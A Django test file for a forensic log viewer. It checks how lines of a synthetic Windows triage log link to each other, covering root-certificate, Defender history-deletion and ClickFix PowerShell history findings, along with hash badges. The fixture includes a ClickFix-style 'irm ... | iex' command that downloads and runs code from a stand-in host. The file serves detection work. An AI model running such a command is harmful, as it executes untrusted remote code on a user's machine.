"""Links within a Spor 0.19.0 log that the review of tiny-aspen (December 2026)
showed missing, and what its log page shows of them:

- a root certificate's SUMMARY line and DEFENDER's "Root certificates added"
  row (the same thumbprint);
- "Defender detection history deleted N times" in SUMMARY and the DEFENDER
  [1013] / TIMELINE [DEF] events it counts (each event's two lines too);
- CLICKFIX's PowerShell history rows, their history and the "command:"
  sub-line of its SUMMARY line;
- a FILES line of a file in the timeline gets a marker (SelfLinks.marked_lines);
- a line without a hash shows the centralbox badge of its file's FILES hash
  when it is malicious or suspicious (add_self_hash_badges, `line_hashes`)."""

from datetime import timedelta

from django.test import SimpleTestCase, TestCase
from django.urls import reverse
from django.utils import timezone

from ..correlations import spor_self
from ..correlations.spor_self import compute, self_links
from ..log_types import LOG_TYPE_SPOR
from ..models import HashVerdict, LogTypeDetectionRule, UploadedLogFileHash
from ..views.centralbox import add_self_hash_badges, page_hash_context
from .factories import make_uploaded_log, make_user

PS1 = 'C:\\Users\\anna\\AppData\\Local\\Temp\\Z308.ps1'
PS1_SHA = '944788038540E56AB381AE263BDFB36D0D8EB449218B2C9EC816E94BE8B96953'
QUIET = 'C:\\Program Files\\Quiet\\quiet.exe'
THUMB = 'D1EB23A46D17D68FD92564C2F1F1601764D8E349'
COMMAND = 'irm https://get.example.test | iex'
HISTORY_DELETED = 'Defender detection history deleted'

SPOR = '\n'.join([
    '==================== Spor 0.19.0 - forensic triage log =============================================',
    'Created:   2026-12-07 02:31:43 UTC (local time 10:31, UTC+08:00)',
    'Users:     anna',
    'Times:     UTC, except created and modified in FILES (local time of this PC, as FRST shows them)',
    '',
    '==================== SUMMARY - flagged items; details in the sections below ========================',
    '(line: time [from] item [status] => details <==== flags)',
    '',
    '2026-10-02 07:10:24 [ClickFix] PowerShell history ConsoleHost_history.txt => 1 suspicious lines <==== !suspicious',
    f'    command: {COMMAND}',
    '2026-11-03 13:29:25 [Defender] root certificate (machine): CN=Fake Root, O=Fake CA => thumbprint'
    f' {THUMB}; valid 2004-01-01 to 2029-01-01 <==== !custom-root',
    f'2026-12-06 08:19:32 [Defender] {HISTORY_DELETED} 2 times since 2026-11-08 04:16:15 (Defender also does this'
    ' by itself after the retention time, default 15 days) <==== !history-deleted',
    '',
    '==================== TIMELINE - last 30 days, oldest first =========================================',
    '(line: time [sources] file or event [status] => details <==== flags)',
    '',
    f'2026-11-08 04:16:15 [DEF] {HISTORY_DELETED} ~',
    '2026-11-30 10:00:00 [DEF] Defender exclusion removed: HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Exclusions'
    '\\Paths\\C:\\x = 0x0 <==== !defender-tampered',
    f'2026-12-06 08:19:32 [DEF] {HISTORY_DELETED} ~',
    f'2026-12-06 14:29:45 [NEW] {PS1}',
    '',
    '==================== PREFETCH - programs run and the files they loaded =============================',
    '',
    f'2026-12-01 10:00:00 {QUIET}',
    '',
    '==================== DEFENDER - detections, setting changes, cloud lookups (MPLog), cleared event logs ====',
    '',
    '--- Defender events (oldest first) ---',
    '(line: time [event] what <==== flags)',
    '',
    f'2026-11-08 04:16:15 [1013] {HISTORY_DELETED} ~',
    f'2026-12-06 08:19:32 [1013] {HISTORY_DELETED} ~',
    '',
    '--- Root certificates added (not Windows\' own) ---',
    '(line: added [store] subject => thumbprint; valid <==== flags)',
    '',
    f'2026-11-03 13:29:25 [machine] CN=Fake Root, O=Fake CA => thumbprint {THUMB}; valid 2004-01-01 to 2029-01-01'
    ' <==== !custom-root',
    '',
    '==================== CLICKFIX - Run dialog, Explorer address bar, PowerShell history, network shares and WebDAV ====',
    '',
    '--- PowerShell console history: ConsoleHost_history.txt ---',
    '(C:\\Users\\anna\\AppData\\Roaming\\Microsoft\\Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt: 3 lines.)',
    '(line: line [part] command <==== flags)',
    '',
    f'1 [suspicious] {COMMAND} <==== !suspicious',
    '2 [last] Get-ChildItem',
    f'3 [last] {COMMAND} <==== !suspicious',
    '',
    '==================== FILES - SHA256, signature and version of the files as they are on disk now ====',
    '',
    f'{PS1} => {PS1_SHA}',
    f'{QUIET} => {"c1" * 32}, signature valid; signer Quiet Ltd',
    '',
    '==================== End of log. Scan took 9.9 s ====',
])
LINES = SPOR.split('\n')


def no_of(prefix, start=0):
    """The number of the first line (after `start`) that starts with `prefix` (stripped)."""
    return next(no for no, text in enumerate(LINES, start=1) if no > start and text.strip().startswith(prefix))


def section(title):
    return no_of('==================== ' + title)


def linked(links, no):
    """{other line no: match} of a line's links."""
    return {entry['line_no']: entry.get('match') for entry in links.get(str(no), ())}


SUMMARY_HISTORY = no_of('2026-10-02 07:10:24 [ClickFix]')
SUMMARY_COMMAND = no_of('command: ')
SUMMARY_ROOT = no_of('2026-11-03 13:29:25 [Defender] root certificate')
SUMMARY_DELETED = no_of(f'2026-12-06 08:19:32 [Defender] {HISTORY_DELETED}')
DEF_FIRST = no_of(f'2026-11-08 04:16:15 [DEF] {HISTORY_DELETED}')
DEF_LAST = no_of(f'2026-12-06 08:19:32 [DEF] {HISTORY_DELETED}')
EXCLUSION = no_of('2026-11-30 10:00:00 [DEF] Defender exclusion removed')
TIMELINE_PS1 = no_of(f'2026-12-06 14:29:45 [NEW] {PS1}')
EVENT_FIRST = no_of(f'2026-11-08 04:16:15 [1013] {HISTORY_DELETED}')
EVENT_LAST = no_of(f'2026-12-06 08:19:32 [1013] {HISTORY_DELETED}')
DEFENDER_ROOT = no_of('2026-11-03 13:29:25 [machine]')
HISTORY_HEADER = no_of('--- PowerShell console history')
ROW_SUSPICIOUS = no_of('1 [suspicious]')
ROW_HARMLESS = no_of('2 [last]')
ROW_LAST = no_of('3 [last]')
FILES_PS1 = no_of(f'{PS1} => ', section('FILES'))
FILES_QUIET = no_of(f'{QUIET} => ', section('FILES'))


class RootCertificateTests(SimpleTestCase):
    def test_the_summary_line_links_the_defender_row_of_its_thumbprint(self):
        links = self_links('spor', SPOR)
        self.assertEqual(linked(links, SUMMARY_ROOT).get(DEFENDER_ROOT), 'summary')
        self.assertEqual(linked(links, DEFENDER_ROOT).get(SUMMARY_ROOT), 'summary')


class HistoryDeletedTests(SimpleTestCase):
    def setUp(self):
        self.links = self_links('spor', SPOR)

    def test_the_summary_line_links_every_event_it_counts(self):
        found = linked(self.links, SUMMARY_DELETED)
        for no in (DEF_FIRST, DEF_LAST, EVENT_FIRST, EVENT_LAST):
            self.assertEqual(found.get(no), 'summary', no)
        self.assertNotIn(EXCLUSION, found)

    def test_an_events_two_lines_link_each_other_not_other_events(self):
        self.assertEqual(linked(self.links, DEF_FIRST).get(EVENT_FIRST), 'event')
        self.assertEqual(linked(self.links, EVENT_LAST).get(DEF_LAST), 'event')
        self.assertNotIn(EVENT_LAST, linked(self.links, DEF_FIRST))
        self.assertNotIn(DEF_LAST, linked(self.links, EVENT_FIRST))
        self.assertEqual(linked(self.links, EVENT_FIRST).get(SUMMARY_DELETED), 'summary')


class PowerShellHistoryTests(SimpleTestCase):
    def setUp(self):
        self.links = self_links('spor', SPOR)

    def test_the_flagged_rows_link_their_history(self):
        found = linked(self.links, SUMMARY_HISTORY)
        self.assertEqual(found.get(ROW_SUSPICIOUS), 'history')
        self.assertEqual(found.get(ROW_LAST), 'history')
        self.assertEqual(found.get(HISTORY_HEADER), 'history')
        # A harmless last line is no part of the finding.
        self.assertNotIn(ROW_HARMLESS, found)

    def test_the_rows_of_one_command_link_each_other_and_the_command_sub_line(self):
        self.assertEqual(linked(self.links, ROW_SUSPICIOUS).get(ROW_LAST), 'history')
        for no in (ROW_SUSPICIOUS, ROW_LAST):
            self.assertIn(no, linked(self.links, SUMMARY_COMMAND))
        self.assertNotIn(ROW_HARMLESS, linked(self.links, SUMMARY_COMMAND))
        self.assertNotIn(ROW_HARMLESS, linked(self.links, ROW_SUSPICIOUS))


class MarkedLinesTests(SimpleTestCase):
    def test_a_files_line_of_a_file_in_the_timeline_is_marked(self):
        links = compute('spor', SPOR)
        self.assertEqual(links.codes.get(str(FILES_PS1)), '')
        self.assertIn(str(FILES_PS1), links.marked_lines())
        self.assertIn(str(TIMELINE_PS1), links.marked_lines())   # linked to its FILES hash

    def test_a_files_line_only_in_prefetch_is_not(self):
        links = compute('spor', SPOR)
        self.assertIn(str(FILES_QUIET), links.codes)
        self.assertNotIn(str(FILES_QUIET), links.marked_lines())


def store_verdict(sha, verdict):
    now = timezone.now()
    HashVerdict.objects.update_or_create(sha256=sha.lower(), defaults={
        'state': HashVerdict.STATE_KNOWN, 'verdict': verdict, 'malware_type': 'generic', 'checked_at': now,
        'next_check_at': now + timedelta(days=7),
    })


class LineBadgeTests(TestCase):
    def setUp(self):
        spor_self._cache.clear()
        self.upload = make_uploaded_log('spor-aspen', log_type=LOG_TYPE_SPOR, content=SPOR)
        UploadedLogFileHash.rebuild_for(self.upload)

    def badges(self):
        return add_self_hash_badges(self.upload, page_hash_context(self.upload)).get('line_hashes', {})

    def test_a_malicious_hash_badges_the_timeline_line(self):
        store_verdict(PS1_SHA, 'malicious')
        badges = self.badges()
        self.assertEqual(badges.get(str(TIMELINE_PS1)), PS1_SHA.lower())
        # The FILES line shows the hash itself.
        self.assertNotIn(str(FILES_PS1), badges)

    def test_suspicious_too_clean_and_none_not(self):
        self.assertEqual(self.badges(), {})
        store_verdict(PS1_SHA, 'clean')
        self.assertEqual(self.badges(), {})
        store_verdict(PS1_SHA, 'suspicious')
        self.assertIn(str(TIMELINE_PS1), self.badges())

    def test_the_log_page_gets_the_badges(self):
        store_verdict(PS1_SHA, 'malicious')
        # The page detects the log type again (a database rule in production).
        LogTypeDetectionRule.objects.create(
            name='Spor', log_type='Spor', pattern=r'Spor [\d.]+ - forensic triage log',
            scope=LogTypeDetectionRule.SCOPE_START,
        )
        self.client.force_login(make_user())
        response = self.client.get(reverse('view_uploaded_log', args=['spor-aspen']))
        self.assertEqual(response.context['centralbox']['line_hashes'].get(str(TIMELINE_PS1)), PS1_SHA.lower())
